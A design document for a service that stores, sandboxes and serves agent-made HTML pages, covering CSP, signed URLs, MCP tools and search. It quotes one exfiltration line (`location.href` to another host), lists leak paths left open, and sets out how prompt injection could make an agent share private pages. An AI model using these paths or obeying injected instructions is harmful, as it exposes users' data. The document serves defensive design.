# P — Artifact hosting

Status: all three phases of the [build order](#build-order) are built: storing,
serving, publishing from agents, and search. The operator's
choices are recorded under [Decisions](#decisions). Sharing with people and teams,
and ownership transfer, were added later: see
[Q](Q-artifact-comments-and-data.md), phase 1.

## Scope

ctxlayer stores, serves and indexes single-file HTML pages ("artifacts")
produced by an agent, so that they can be found and opened by anyone signed in
to the deployment, without a claude.ai account.

| In v1 | Not in v1 |
|---|---|
| One self-contained HTML file per artifact, up to 10 MiB | Multi-file sites, separate assets |
| Private or org-wide visibility; since [Q](Q-artifact-comments-and-data.md) also named people and teams | Anonymous public links (added later, see [Public links](#public-links)) |
| Immutable versions, revert; since [Q](Q-artifact-comments-and-data.md) also comments | Collaborative editing |
| Publish and read over MCP | Inline rendering in the Claude conversation |
| Search through `search_docs` / `/api/search` | Live data, shared storage, `window.claude.*` |

An artifact that calls `window.claude.*` still loads. Those calls fail, because
the runtime is supplied by claude.ai.

## Architecture

```
agent ── publish_artifact ──► /mcp (both lanes) ──► D1 + R2
  └───── PUT file ──────────► artifact host /_artifact/upload/<token> ──► D1 + R2

browser ─► app host  /a/:id   (SPA, session cookie)
             │ GET /api/artifacts/:id/view-url
             └ <iframe> ─► artifact host /_artifact/view/<token>  (no cookie)
```

The same Worker serves both hosts. The artifact host answers only
`/_artifact/*`.

## Permanent address

`https://<app host>/a/<id>` is a public contract. People put it in documents and
messages, so its shape does not change (`artifactPath` in `packages/shared`).

| Event | Address |
|---|---|
| New version, revert, new title, share, unshare, transfer | Same. It shows the current version |
| Artifact deleted, or not shared with the reader | "Does not exist". The id is never given to another page |
| Reader signed out | Sign-in, then back to the page |
| Artifact host renamed | Same. That host appears only in the short-lived URLs inside the page |
| App host renamed | Changes, unless the old host redirects |

- The id is random. The slug is accepted by the MCP tools but is not in the address,
  because it is derived from the title.
- `/a/<name>.md` belongs to a document in a root folder named `a`. Artifact ids
  contain no dot.
- Upload and view URLs are credentials with a short life, and are not addresses.

## Serving and isolation

An artifact runs arbitrary JavaScript. Served from the app origin, it could call
`/api/*` as the viewer. Four controls apply.

### 1. Separate host

New optional var `ARTIFACT_PUBLIC_URL`, e.g. `https://artifacts.<deployment>`.
Unset means the feature is off: routes return 404, and the MCP tools and SPA
menu entry are not registered. There is no same-host fallback.

- `util/artifact-host.ts` follows the pattern of `util/mcp-host.ts`, and runs in
  `index.ts` before the OAuthProvider. On the artifact host, any Worker path
  other than `/_artifact/*` returns 404. On other hosts, `/_artifact/*` returns
  404. This also prevents a session cookie being issued on the artifact host.
- `/_artifact/*` is added to `run_worker_first` in `wrangler.toml` and in the
  per-deployment templates. That list has no documented hostname syntax, so other paths
  on the artifact host can return the SPA shell. The shell cannot sign in there,
  because `/api`, `/idp` and `/oauth` return 404.
- A sibling subdomain is sufficient. The session cookie is `__Host-` prefixed
  and is not sent to it.

### 2. Signed view URL

The artifact host has no session, so the URL is the credential.

- Payload: `{ artifactId, revisionId, exp }`, valid for 60 seconds.
- Signature: `hmacSign` from `auth/session.ts` with `SESSION_COOKIE_SECRET`, over
  `artifact-view:v1.<body>`. The prefix prevents a view token being accepted as a
  session cookie, or the reverse. Upload tokens use `artifact-upload:v1.`.
- `/api/artifacts/:id/view-url` runs `requireUser` and the read check before
  signing. The view route re-reads the artifact row, so deletion takes effect
  immediately. Unsharing takes effect within 60 seconds.
- Request URLs appear in Workers Logs (`invocation_logs = true`). The short
  lifetime limits the use of a logged token.

### 3. Response policy

```
Content-Security-Policy:
  sandbox allow-scripts allow-modals allow-downloads allow-popups allow-popups-to-escape-sandbox;
  default-src 'none';
  script-src 'unsafe-inline' 'unsafe-eval' blob: <script CDNs>;
  style-src 'unsafe-inline' https://fonts.googleapis.com <script CDNs>;
  font-src data: https://fonts.gstatic.com <script CDNs>;
  img-src data: blob:; media-src data: blob:; worker-src blob:;
  connect-src 'none'; form-action 'none'; base-uri 'none';
  frame-ancestors <PUBLIC_BASE_URL>
Content-Type: text/html; charset=utf-8
X-Content-Type-Options: nosniff
Referrer-Policy: no-referrer
Cache-Control: private, no-store
```

- `allow-same-origin` is omitted. All artifacts share one host, and the opaque
  origin is what stops one artifact reading another's storage. Consequence:
  `localStorage` and `document.cookie` throw `SecurityError`.
- Script CDNs: `cdnjs.cloudflare.com`, `cdn.jsdelivr.net`, `unpkg.com`,
  `cdn.tailwindcss.com`, `code.jquery.com`. These are the hosts Claude's own
  artifact guidance uses, so existing pages keep working.
- The iframe carries the same `sandbox` tokens. The SPA tells it
  only which texts have a comment, and its own shared data (Q).

### 4. `frame-src` on the app

The SPA policy in `apps/web/public/_headers` has `frame-src 'none'`. It becomes
`frame-src <ARTIFACT_PUBLIC_URL>`, injected into `dist/_headers` by
`scripts/deploy.mjs`, next to the existing HSTS injection. One build serves
several deployments, so the injection must **replace** the value on each run. The
HSTS step only appends when absent, and that logic is not reusable here.

This directive also closes a data path that the artifact's own policy leaves
open: `location.href = 'https://other/?data'`.

Tested 2026-12-22, headless Chrome 159, artifact page with the sandbox and
`connect-src 'none'`:

| Parent `frame-src` | `fetch` | Image request | Self-navigation |
|---|---|---|---|
| `*` | blocked | blocked | **reached the other host** |
| artifact host only | blocked | blocked | blocked |

The built viewer gave the same result in Chrome on 2026-12-22, and
`localStorage`, `document.cookie` and parent access were blocked too.
Firefox and Safari are untested. The CSP3 text we read does not settle the
behaviour, so all three browsers belong in the acceptance tests.

### Residual exposure

- A popup opened on a click can carry data in its URL. Removing `allow-popups`
  closes this and also disables outbound links.
- WebRTC is not reliably covered by CSP.
- The data at risk is the page's own content and what a viewer types into it.
  The viewer's session is not reachable.
- A page can imitate a sign-in form. The bar with
  ctxlayer's name sits outside the iframe on every page. The author is one click away
  in its menu, not always visible.

### Cloudflare Access

On a deployment behind Access, the artifact host must be reachable without an
Access login. An Access redirect inside the iframe is blocked by `frame-src`, and
`curl` uploads carry no Access session. The signed token is the gate, as the
bearer token is on the dedicated MCP host.

## Storage

Migration `0044_artifacts.sql`:

```sql
CREATE TABLE artifacts (
  id             TEXT PRIMARY KEY,
  slug           TEXT NOT NULL UNIQUE,
  title          TEXT NOT NULL,
  description    TEXT NOT NULL,
  visibility     TEXT NOT NULL DEFAULT 'private'
                 CHECK (visibility IN ('private', 'org')),
  current_rev_id TEXT,              -- NULL until the first upload lands
  chunk_count    INTEGER NOT NULL DEFAULT 0,
  created_by     TEXT REFERENCES users(id) ON DELETE SET NULL,
  created_at     INTEGER NOT NULL,
  updated_at     INTEGER NOT NULL,
  deleted_at     INTEGER
);
CREATE INDEX idx_artifacts_updated ON artifacts(updated_at DESC)
  WHERE deleted_at IS NULL;

CREATE TABLE artifact_revisions (
  id           TEXT PRIMARY KEY,
  artifact_id  TEXT NOT NULL REFERENCES artifacts(id) ON DELETE CASCADE,
  author_id    TEXT REFERENCES users(id) ON DELETE SET NULL,
  byte_size    INTEGER NOT NULL,
  content_hash TEXT NOT NULL,
  created_at   INTEGER NOT NULL,
  stored_at    INTEGER              -- NULL while the R2 write is in flight
);
CREATE INDEX idx_artifact_revs ON artifact_revisions(artifact_id, created_at DESC);

CREATE TABLE artifact_tags (
  artifact_id TEXT NOT NULL REFERENCES artifacts(id) ON DELETE CASCADE,
  tag_kind    TEXT NOT NULL CHECK (tag_kind IN ('team', 'product', 'tag')),
  tag_value   TEXT NOT NULL,
  PRIMARY KEY (artifact_id, tag_kind, tag_value)
);
CREATE INDEX idx_artifact_tags_lookup ON artifact_tags(tag_kind, tag_value);
```

- User references are nullable with `ON DELETE SET NULL`. `deleteUser` needs no
  new statement, and the tables do not add to the parent-rebuild constraint in
  `G-conventions.md` §G1. A deleted user's private artifacts can be
  opened by nobody until an admin hands them over.
- R2: `artifacts/{id}/revisions/{revId}.html` in `DOCS_BUCKET`, stored verbatim
  and immutable. There is no snapshot object; `current_rev_id` is the pointer.
  `revision-store.ts` is typed to BlockNote JSON, so this is a separate module,
  `storage/artifacts-r2.ts`.
- Claude writes artifact files without a doctype, because claude.ai adds the
  document skeleton at publish. The view route adds doctype, charset and viewport
  when the file has no doctype.
- One file per version. Publishing replies list local files the page refers to
  (`artifacts/local-files.ts`); the agent embeds them and publishes again. They also
  name storage that does not work here, such as `localStorage`
  (`artifacts/storage-use.ts`); the agent rewrites it to shared data. ctxlayer does not
  translate it while the page runs: that would show private settings to everyone.
- A deleted artifact stops opening at once. The nightly run removes its rows, files
  and vectors for good after 30 days (`artifacts/purge.ts`). An artifact whose first upload never arrives stays as an
  unlisted row.

## Access

`artifactLevel` in `artifacts/artifact-access.ts` decides, for every surface.
The levels (view, edit, owner), the grants to people and teams, and transfer are
described in [Q](Q-artifact-comments-and-data.md), phase 1.

- Read: anyone with a level: owner, a grant, or `visibility = 'org'`.
- Publish a version, revert: `edit` or higher. Share, transfer, delete: owner.
- An admin has no level of their own. **Admin · Artifacts** (`api/admin-artifacts.ts`)
  lists every page by title and owner, only to transfer or delete it.
- An artifact the caller cannot read returns the same result as one that does
  not exist.
- Team and product tags organize. They do not gate reads.
- New artifacts are private. The owner shares one in the SPA, or asks an agent to,
  through `share_artifact`.
- An agent acting on injected instructions can therefore share the caller's own
  artifacts with the organization, a team or a person. Limits on this:
  - Sharing is a separate tool, never a side effect of `publish_artifact`. Clients
    that ask for approval per tool can ask for this one alone. One exception: a
    mention in `comment_on_artifact` gives that colleague comment access.
  - It is owner-only, so an admin's agent cannot expose someone else's private page.
  - The tool description limits it to an explicit request from the user. This is
    guidance, not enforcement.
  - Reach is the organization. No tool makes or changes a [public link](#public-links),
    and none transfers ownership.
  - Each change is audited, marked `via: agent` when a tool made it, and the owner
    can reverse it.
- A new version of a shared artifact is live immediately. The agent is told so in
  the tool result.

## Public links

With `ARTIFACT_PUBLIC_LINKS = "on"`, the owner can give an artifact one public link:
`<artifact host>/_artifact/public/<random id>`, open to anyone without signing in.
It is on the artifact host because the app host may be behind an access gateway.

- **Fixed version.** The link shows the version, and the title, that the owner made
  public. Publishing and restoring do not change it. The owner moves it to the current
  version under Share. Otherwise anyone who can edit, or an agent acting for them,
  could put text on the internet by updating the page.
- **People only.** There is no tool for it. `publish_artifact` and `share_artifact` tell
  the owner's agent that a public link exists.
- **When it ends.** The owner or an admin removes it, the artifact is deleted or handed
  over, the owner's account is suspended or deleted, or the setting is turned off. A
  removed address never returns. After a suspension or the setting, it does.
- **Our own frame.** The address serves an empty page of ours, without script, that
  the artifact fills in a sandboxed `<iframe>` from `…/page`. Visitors see only the
  artifact. Its `frame-src` is what stops the
  artifact navigating to another site with what a visitor typed, as the app's does.
  `…/page` opened by itself redirects to the frame.
- **Home screen.** A visitor can add the page to the home screen of a phone. It then
  opens full screen, under its pinned title and a plain icon that is the same for every
  page: `home-screen.ts`. There is no service worker, on purpose: a copy for offline use
  would still open after the link was removed.
- **Not included.** Comments, and shared data: `window.ctxlayer.data` answers
  `unavailable`.
- **Not indexed.** `X-Robots-Tag: noindex` on every response. Search engines that
  ignore it, and copies people made, are out of reach.
- **Rate limit.** 300 requests a minute per address, through the `PUBLIC_PAGE_LIMITER`
  binding. A visit takes three: the frame, the page and the manifest.
- **Audit.** `artifact.public_link_create`, `_update` and `_remove`.

Stored in `artifact_public_links` (migration `0056`), and not as a third `visibility`:
changing that `CHECK` means rebuilding a table that seven others reference.

What remains: a page can imitate a sign-in form, and nothing tells visitors that a user
made it (from the home screen they do not see the address either); a link that is clicked
can carry data to another site; and a page that is reported for abuse can harm the
reputation of the domain.

## Interfaces

### MCP tools

The tools are absent when `ARTIFACT_PUBLIC_URL` is unset.
Defined once in `mcp/builtins/artifacts.ts` and added to `SHARED_BUILTINS`, which
serves both lanes. They are appended at the end, so `RELOAD_UPSTREAMS_POSITION` is
unaffected. Titles and descriptions go in `packages/shared/src/builtin-tools.ts`.

| Tool | Input | Result |
|---|---|---|
| `publish_artifact` | `title`, `description`, `tags?`, `artifact?` (address, id or slug, to add a version), `html?` | With `html`: stored, returns the permanent address. Without: also returns an upload URL and command |
| `share_artifact` | `artifact`, and any of `visibility` (`org` or `private`), `people` and `teams` (each with `view`, `edit` or `none`) | Who can open it, and the address. Owner only |
| `list_artifacts` | `query?`, `mine?`, `limit?` | Title, description, owner, the caller's level, visibility, address. Matches title, description, owner and tags, including artifacts that search does not cover |
| `get_artifact` | `artifact`, `format`: `text` (default), `html` or `download_url` | Extracted text, the source, or a 60-second URL to fetch the source with a shell |

- With `artifact`, a given title, description or tag list replaces the current one at
  once, also when the file is still to be uploaded. Omitted ones are kept.
  They belong to the artifact, not to a version, so a revert leaves them as they are.
- `html` is limited to 256 KiB. It costs the model a full rewrite of the page, so
  the tool description directs clients with a shell to the upload URL.
- `get_artifact` returns at most 256 KiB inline. Longer text is cut off; longer source
  is refused with a pointer to `download_url`.
- `get_artifact` output passes through `sanitizeUntrustedText`. Pages can contain
  upstream text, and the `⟦ctxlayer⟧` marker must stay unforgeable.
- The static server instructions do not mention the tools. Their descriptions and the
  skill do.

### Upload

`PUT <artifact host>/_artifact/upload/<token>`, raw HTML body, limit 10 MiB.

1. The token carries `{ userId, artifactId, revisionId, exp }`, valid 10 minutes.
2. The handler verifies it, re-checks that the user is active and may edit the artifact, and
   reads the body with the size cap.
3. It inserts the revision row. The primary key makes the token single-use: a
   second request conflicts and returns 409 before any R2 write.
4. It writes R2, then sets `stored_at` and `current_rev_id` in one batch.

If step 4 fails, the row is removed so that the token can be retried. If the
Worker stops between steps, the row keeps `stored_at = NULL`, is not listed, and a
new URL is required.

### REST

`/api/artifacts`, `requireUser`, `requireCsrf` on every mutation, audited through
`auditFromCtx`: list, read, change visibility, grants, transfer, delete, list versions,
revert, `view-url`. Listing or opening earlier versions needs `edit`; other readers
get the current one.

No REST route adds a page or a version, or changes title, description or tags.
Those come from `publish_artifact` only.

### SPA

- `/app/artifacts`: list with search, tag filter, "Mine" and "My private". It has no upload.
- `/a/:id`: a slim bar above the iframe, outside the app shell. It shows ctxlayer's
  name and mark, so the page is not taken for one on another service, then the title,
  comments and sharing. Its menu has owner, publisher, sharing, versions (view and
  restore) and delete.

The share link is the [permanent address](#permanent-address).

## Search

Org-visible artifacts are indexed in the existing dense and lexical indexes.
Others are never embedded; `list_artifacts` covers them for those who can open them.

| Area | Change |
|---|---|
| `artifacts/search-index.ts` | Makes the index match one artifact as it is now: index it when shared, clear it otherwise. Text comes from `HTMLRewriter`, excluding `script` and `style`, up to 200,000 characters |
| `queues/reindex-consumer.ts` | Accepts a second message shape, `{ artifactId }` |
| `rag/index.ts` | Optional `kind: 'artifact'` in chunk metadata. `docId` holds the artifact id |
| `rag/search.ts` | Resolves artifact ids against D1, before reranking, and drops any that is not org-visible or whose version is not the published one |
| `McpSearchHit`, `SearchDocGroup` | Optional `kind`, so the agent calls `get_artifact` and the SPA links to the viewer. The agent also gets `url` |
| Publish, share, unshare, revert, delete | Each sends the same message. The D1 check covers the interval |
| `api/admin-docs.ts` | "Reindex all" includes artifacts |

The D1 check is required. `search_docs` returns raw hits without confirming the
document exists, so an unshared artifact, or text its author has replaced, would
otherwise remain readable in snippets. An updated page is absent from results until
its new version is indexed. A page rendered entirely by JavaScript yields no text, so title and
description are always embedded.

## Enabling it in Claude clients

Checked against the Claude documentation on 2026-12-22. No documented setting
points Claude's built-in Artifact tool at another host. The extension points are
the connector, a skill, a plugin and, where hooks run, a hook.

### What each client supports

| | Claude Code (CLI, desktop Code tab) | Cowork | Chat (desktop, web) |
|---|---|---|---|
| ctxlayer tools through the connector | Yes | Yes | Yes |
| Skill that says when to publish here | Yes | Yes | Yes |
| Hook on the built-in Artifact tool | Yes | Hooks run in sessions on the user's computer; matching `Artifact` is untested | No, except in the unified chat and Cowork experience |
| Upload by `curl` | Yes | Only if an admin allows the artifact host under **Organization settings > Capabilities > Additional allowed domains** | Not documented; assume no |
| Fallback, also when the upload is blocked | Inline `html`, 256 KiB | Inline `html`, 256 KiB | Inline `html`, 256 KiB |

### Level 1: connector and skill

Deploying the four tools makes them available to every connected user. A skill,
[`skills/publish-artifact`](../../skills/publish-artifact/SKILL.md), then supplies the
behaviour. The operator imports it as an org skill:

- When the user asks to publish or share a page inside the organization, use
  `publish_artifact`, not the built-in tool.
- With a shell: write the file, request an upload URL, `curl -T` the file.
  Without one: pass `html`.
- To update, pass the existing artifact's id. To edit a page, fetch it with
  `format: "download_url"`, or `"html"` without a shell.
- Call `share_artifact` only when the user asked to share or named an audience in the
  organization. Otherwise the artifact stays private.
- Return the permanent address, and say who can open it.

ctxlayer already serves org skills to clients that support the MCP skills
extension, so an org skill needs no installation there. Other clients receive it
through the plugin. The skill is guidance: Claude can still choose the built-in
tool.

### Level 2: plugin

One plugin in the organization's private marketplace repository serves all
clients. Each client skips the components it does not load.

```
plugins/artifacts/
  .claude-plugin/plugin.json
  .mcp.json                          → the deployment's /mcp URL
  skills/publish-artifact/SKILL.md
```

| Audience | Distribution |
|---|---|
| Chat, Cowork, and Claude Code sessions that sync from a claude.ai account | **Organization settings > Plugins & skills**, synced from the repository, set to **Installed by default** or **Required** |
| Other Claude Code installations | Managed settings: `extraKnownMarketplaces` and `enabledPlugins` |

Claude Code synchronizes account plugins from v2.1.273. If both routes deliver the
plugin, the managed copy is used. The repository must be private or internal, and
the plugin must not have a top-level `bin/` directory.

### Level 3: redirect the built-in tool (Claude Code)

A `PreToolUse` hook with matcher `Artifact` denies the call and returns a reason
that Claude reads:

```json
{ "hookSpecificOutput": {
    "hookEventName": "PreToolUse",
    "permissionDecision": "deny",
    "permissionDecisionReason": "Publish this page with ctxlayer publish_artifact, using the upload URL." } }
```

The hook must deny only new plain pages: `action` absent or `publish`, with no
`url` and no `type_url`. Denying every call would also block reading claude.ai
artifacts and creating slide decks or documents.

An `mcp_tool` hook cannot do the publishing itself. It can pass
`${tool_input.file_path}`, but a remote server cannot read that local path.

Turning the built-in tool off is the stricter alternative:

| Scope | Setting |
|---|---|
| One user or project | `"enableArtifact": false`, or `Artifact` in `permissions.deny` |
| Managed machines | `"enableArtifact": false` in managed settings |
| Whole organization, all clients | **Organization settings > Artifacts** toggle. Existing artifacts can then no longer be opened |

### Mechanisms not used in v1

| Mechanism | Reason |
|---|---|
| MCP file transfer (`io.modelcontextprotocol/files`, beta) | Passes files from chat to a connector without inline HTML. Requires a listing in the Connectors Directory and file hosts approved by Anthropic. A connector added by URL does not qualify |
| MCP Apps with an embedded site | Would show the artifact inside the conversation. For connectors added by URL, embedding is limited to certain organizations and needs user approval. It also requires Claude's hosts in `frame-ancestors` |
| Local MCP server (`.mcpb`) | Could read and upload local files, but does not run in chat and adds an installation. `curl` covers the same cases |

### Rollout

Level 1 ships with the tools. The plugin follows if clients without the MCP skills
extension need it. The built-in Artifact tool stays on. Level 3 is
documented but not planned: a denied built-in call leaves the user without a page if
the upload fails.

## Configuration

| Item | Change |
|---|---|
| `ARTIFACT_PUBLIC_URL` | New `[vars]` entry and `env.ts` field |
| Route | Additional `custom_domain` route, rendered like the MCP host |
| `ARTIFACT_PUBLIC_LINKS` | Optional `[vars]` entry: `on` allows public links |
| `PUBLIC_PAGE_LIMITER` | Rate limit binding for public pages |
| `run_worker_first` | Add `/_artifact/*` |
| `scripts/deploy.mjs` | Replace `frame-src` per deployment |
| Local dev | `https://127.0.0.1:8787`. The mkcert certificate already covers it, and it is a different host from `localhost` |

No new Cloudflare resource is needed. D1, R2, Vectorize and the reindex queue are
existing bindings.

## Build order

1. **Store and serve** (built). Migration, R2 module, artifact host, view tokens, REST,
   SPA pages, deploy changes.
2. **Publish from agents** (built). Permanent address, four tools, upload route, skill.
3. **Search** (built). Indexing, retrieval filter, result types.

## Acceptance tests

- Artifact host: `/api/me`, `/idp/*`, `/oauth/*` and `/mcp` return 404. App host:
  `/_artifact/*` returns 404.
- A view token is rejected as a session cookie, a session cookie as a view token,
  and an upload token as a view token.
- Expired token, deleted artifact, suspended uploader and reused upload token are
  each rejected.
- An artifact that is not shared with a user is absent from `list_artifacts`, `get_artifact`,
  `search_docs` and `/api/search` for them, including directly after
  unsharing.
- Both MCP lanes return identical results for the four tools.
- In Chrome, Firefox and Safari: a page attempting `fetch`, an image request,
  self-navigation, `localStorage` and parent access is blocked on each.
- `publish_artifact` never changes visibility. `share_artifact` is refused for
  anyone but the owner, admins included, and writes an audit row.
- From Claude Code, Cowork and chat: "publish this page for my team" results in a
  ctxlayer artifact. Record which upload path each client used.
- Two consecutive deploys with different hosts from one build each carry their own
  `frame-src`.

## Alternatives considered

| Option | Reason not chosen |
|---|---|
| Same host with a `sandbox` header only | One missing header would expose the session |
| One subdomain per artifact | Wildcard certificate and DNS per deployment. The opaque origin already separates artifacts |
| Cookie session on the artifact host | A second sign-in, and a credential next to untrusted script |
| `documents` with a new `kind` | Documents are Yjs-owned BlockNote content with git write-back and open read. HTML shares none of these |
| Separate Vectorize index | A new resource per deployment, and results from two indexes to merge |
| HTML as a tool argument only | The model regenerates the page on every publish |

## Decisions

Taken by the operator on 2026-12-22.

| Question | Decision |
|---|---|
| Host name | `artifacts.<domain>` on each deployment. It is not part of share links, so it can change later |
| Audience | Private or whole organization. Changed on 2026-12-23: also named people and teams, see [Q](Q-artifact-comments-and-data.md) |
| Who may share with the organization | The owner in the SPA, or the owner's agent when asked |
| How pages get in | Through the publish skill only. The SPA has no upload |
| Editable details | None in the SPA. Title, description and tags are what the last publish sent |
| Address | Permanent, see [above](#permanent-address) |
| Cleanup of deleted pages | Permanently removed 30 days after deletion |
| External scripts | Allowed from the listed CDNs. Viewers' browsers contact those hosts |
| Built-in Artifact tool in Claude Code | Stays on. The skill guides the choice |
